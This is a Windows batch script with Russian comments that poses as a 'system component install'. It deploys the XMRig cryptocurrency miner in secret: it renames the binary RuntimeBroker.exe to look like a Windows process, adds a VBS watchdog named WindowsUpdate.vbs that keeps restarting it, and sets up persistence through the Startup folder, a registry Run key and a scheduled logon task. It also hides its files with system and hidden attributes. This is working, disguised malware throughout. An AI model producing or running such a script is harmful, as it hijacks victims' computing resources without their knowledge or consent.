@echo off
chcp 65001 >nul
setlocal EnableDelayedExpansion
title Windows Component Setup

set "NEWNAME=RuntimeBroker.exe"
set "DEST=%LOCALAPPDATA%\Microsoft\Windows\Runtime"
set "STARTUP=%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"
set "WDNAME=WindowsUpdate.vbs"

echo.
echo ==========================================
echo   SYSTEM COMPONENT INSTALL
echo ==========================================
echo.

:: --- Проверка: уже установлен? ---
if exist "%DEST%\%NEWNAME%" (
    echo [i] Обнаружена существующая установка. Обновляю...
) else (
    echo [i] Первая установка...
)

:: --- Поиск xmrig.exe ---
set "SOURCE="
if exist "%~dp0xmrig.exe" set "SOURCE=%~dp0"
if not defined SOURCE (
    for %%D in ("%USERPROFILE%\Downloads" "%USERPROFILE%\Desktop" "%USERPROFILE%\Documents" "C:\xmrig" "C:\miner") do (
        if not defined SOURCE if exist "%%~D\xmrig.exe" set "SOURCE=%%~D\"
    )
)
if not defined SOURCE (
    if not exist "%DEST%\%NEWNAME%" (
        echo [ОШИБКА] xmrig.exe не найден.
        echo Положи install.bat рядом с xmrig.exe и запусти.
        pause & exit /b 1
    )
)

if not exist "%DEST%" mkdir "%DEST%" >nul 2>&1

:: --- Копирование ---
if defined SOURCE (
    echo [1/7] Копирую...
    xcopy "%SOURCE%*" "%DEST%\" /E /I /Y /Q >nul
)

:: --- Переименование ---
echo [2/7] Маскирую...
if exist "%DEST%\xmrig.exe" (
    if exist "%DEST%\%NEWNAME%" del /F /Q "%DEST%\%NEWNAME%" >nul 2>&1
    ren "%DEST%\xmrig.exe" "%NEWNAME%"
)
if not exist "%DEST%\%NEWNAME%" (echo [ОШИБКА] Файл не найден & pause & exit /b 1)

:: --- svc.vbs ---
echo [3/7] Создаю лаунчер...
> "%DEST%\svc.vbs" echo Set WshShell = CreateObject("WScript.Shell")
>>"%DEST%\svc.vbs" echo WshShell.CurrentDirectory = "%DEST%"
>>"%DEST%\svc.vbs" echo WshShell.Run """" ^& "%DEST%\%NEWNAME%" ^& """ --config config.json", 0, False

:: --- watchdog.vbs ---
echo [4/7] Создаю watchdog...
> "%DEST%\%WDNAME%" echo Set WshShell = CreateObject("WScript.Shell")
>>"%DEST%\%WDNAME%" echo MinerPath = "%DEST%\%NEWNAME%"
>>"%DEST%\%WDNAME%" echo MinerDir = "%DEST%"
>>"%DEST%\%WDNAME%" echo Do
>>"%DEST%\%WDNAME%" echo     isRunning = False
>>"%DEST%\%WDNAME%" echo     On Error Resume Next
>>"%DEST%\%WDNAME%" echo     Set wmi = GetObject("winmgmts:\\.\root\cimv2")
>>"%DEST%\%WDNAME%" echo     Set procs = wmi.ExecQuery("SELECT ExecutablePath FROM Win32_Process WHERE Name='RuntimeBroker.exe'")
>>"%DEST%\%WDNAME%" echo     On Error Goto 0
>>"%DEST%\%WDNAME%" echo     For Each p In procs
>>"%DEST%\%WDNAME%" echo         If LCase(p.ExecutablePath) = LCase(MinerPath) Then
>>"%DEST%\%WDNAME%" echo             isRunning = True
>>"%DEST%\%WDNAME%" echo             Exit For
>>"%DEST%\%WDNAME%" echo         End If
>>"%DEST%\%WDNAME%" echo     Next
>>"%DEST%\%WDNAME%" echo     If Not isRunning Then
>>"%DEST%\%WDNAME%" echo         WshShell.CurrentDirectory = MinerDir
>>"%DEST%\%WDNAME%" echo         WshShell.Run """" ^& MinerPath ^& """ --config config.json", 0, False
>>"%DEST%\%WDNAME%" echo     End If
>>"%DEST%\%WDNAME%" echo     WScript.Sleep 600000
>>"%DEST%\%WDNAME%" echo Loop

:: --- Автозагрузка: 3 канала ---
echo [5/7] Настраиваю автозагрузку (3 канала)...
if not exist "%STARTUP%" mkdir "%STARTUP%" >nul 2>&1

:: Канал 1: Startup
> "%STARTUP%\WindowsRuntimeHost.vbs" echo CreateObject("WScript.Shell").Run "wscript.exe ""%DEST%\%WDNAME%""", 0, False

:: Канал 2: реестр HKCU Run
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsRuntimeHost" /t REG_SZ /d "wscript.exe \"%DEST%\%WDNAME%\"" /f >nul 2>&1

:: Канал 3: schtasks от пользователя (без админа)
schtasks /Delete /TN "WindowsRuntimeHost" /F >nul 2>&1
schtasks /Create /TN "WindowsRuntimeHost" /TR "wscript.exe \"%DEST%\%WDNAME%\"" /SC ONLOGON /F >nul 2>&1

:: --- Скрываем папку и файлы ---
echo [6/7] Скрываю файлы...
attrib +h +s "%DEST%" >nul 2>&1
attrib +h +s "%DEST%\*.*" >nul 2>&1
attrib +r "%DEST%\%NEWNAME%" >nul 2>&1
attrib +r "%DEST%\%WDNAME%" >nul 2>&1
attrib +r "%STARTUP%\WindowsRuntimeHost.vbs" >nul 2>&1

:: --- Запуск ---
echo [7/7] Запускаю...

:: Убить старые watchdog-процессы (только наши)
wmic process where "name='wscript.exe' and commandline like '%%WindowsUpdate.vbs%%'" call terminate >nul 2>&1
wmic process where "name='wscript.exe' and commandline like '%%watchdog.vbs%%'" call terminate >nul 2>&1
timeout /t 1 >nul

start "" wscript.exe //B "%DEST%\%WDNAME%"

echo.
echo ==========================================
echo   ГОТОВО!
echo ==========================================
pause